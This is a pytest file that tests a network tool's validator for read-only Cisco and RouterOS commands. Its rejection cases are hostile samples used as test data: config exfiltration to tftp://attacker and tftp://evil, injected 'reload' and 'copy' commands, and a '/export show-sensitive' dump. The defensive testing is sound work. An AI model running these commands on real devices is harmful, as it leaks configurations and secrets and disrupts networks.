"""cli.show policy tests (SECURITY.md §11, CAPABILITIES.md §6.9)."""

import pytest

from app.capabilities.cli_policy import validate_show_command
from app.core.errors import ErrorCode, NetcomplyError


@pytest.mark.parametrize(
    "cmd",
    [
        "show version",
        "show interfaces",
        "show interfaces status",
        "show ip interface brief",
        "show vlan brief",
        "show spanning-tree vlan 200",
        "show cdp neighbors detail",
        "show etherchannel summary",
        "show mac address-table dynamic",
    ],
)
def test_allow_list_commands_accepted(cmd):
    assert validate_show_command(cmd) == cmd


@pytest.mark.parametrize(
    "cmd",
    [
        "show running-config | redirect tftp://10.1.1.1/config.txt",
        "show tech-support | redirect tftp://attacker/x",
        "show version | tee flash:leak.txt",
        "show interfaces | append tftp://evil/x",
        "show tech-support",
        "show running-config",
        "configure terminal",
        "show version; reload",
        "show version && copy running-config startup-config",
        "reload",
        "write memory",
        "debug ip packet",
        "show version | include Uptime | redirect ftp://x/y",
    ],
)
def test_dangerous_commands_rejected(cmd):
    with pytest.raises(NetcomplyError) as exc:
        validate_show_command(cmd)
    assert exc.value.code == ErrorCode.COMMAND_REJECTED


@pytest.mark.parametrize(
    "cmd",
    [
        "show interfaces | include down",
        "show vlan brief | exclude active",
        "show interfaces | begin Gi1/0/1",
    ],
)
def test_benign_filters_allowed(cmd):
    assert validate_show_command(cmd) == cmd


@pytest.mark.parametrize(
    "cmd",
    [
        "/system identity print",
        "/system resource print",
        "/interface print",
        "/interface ethernet print stats",
        "/ip address print",
        "/ipv6 route print",
        "/ip route print static",
        "/ip firewall filter print",
        "/ip firewall nat print",
        "/ip dhcp-server lease print",
        "/ip service print",
        "/ip ipsec active-peers print",
        "/interface bridge host print",
        "/routing rule print",
    ],
)
def test_routeros_allow_list_commands_accepted(cmd):
    assert validate_show_command(cmd, platform="routeros") == cmd


@pytest.mark.parametrize(
    "cmd",
    [
        "/interface set ether1 disabled=yes",
        "/system reboot",
        "/export show-sensitive",
        "/export",
        "/interface print; /system reboot",
        "/interface print | tee flash:out.txt",
        "/interface ethernet monitor ether1 once",
        "/ip firewall filter add chain=input action=drop",
        "/system resource print where free-memory>0",
        "show version",
    ],
)
def test_routeros_writes_and_unlisted_commands_rejected(cmd):
    with pytest.raises(NetcomplyError) as exc:
        validate_show_command(cmd, platform="routeros")
    assert exc.value.code == ErrorCode.COMMAND_REJECTED
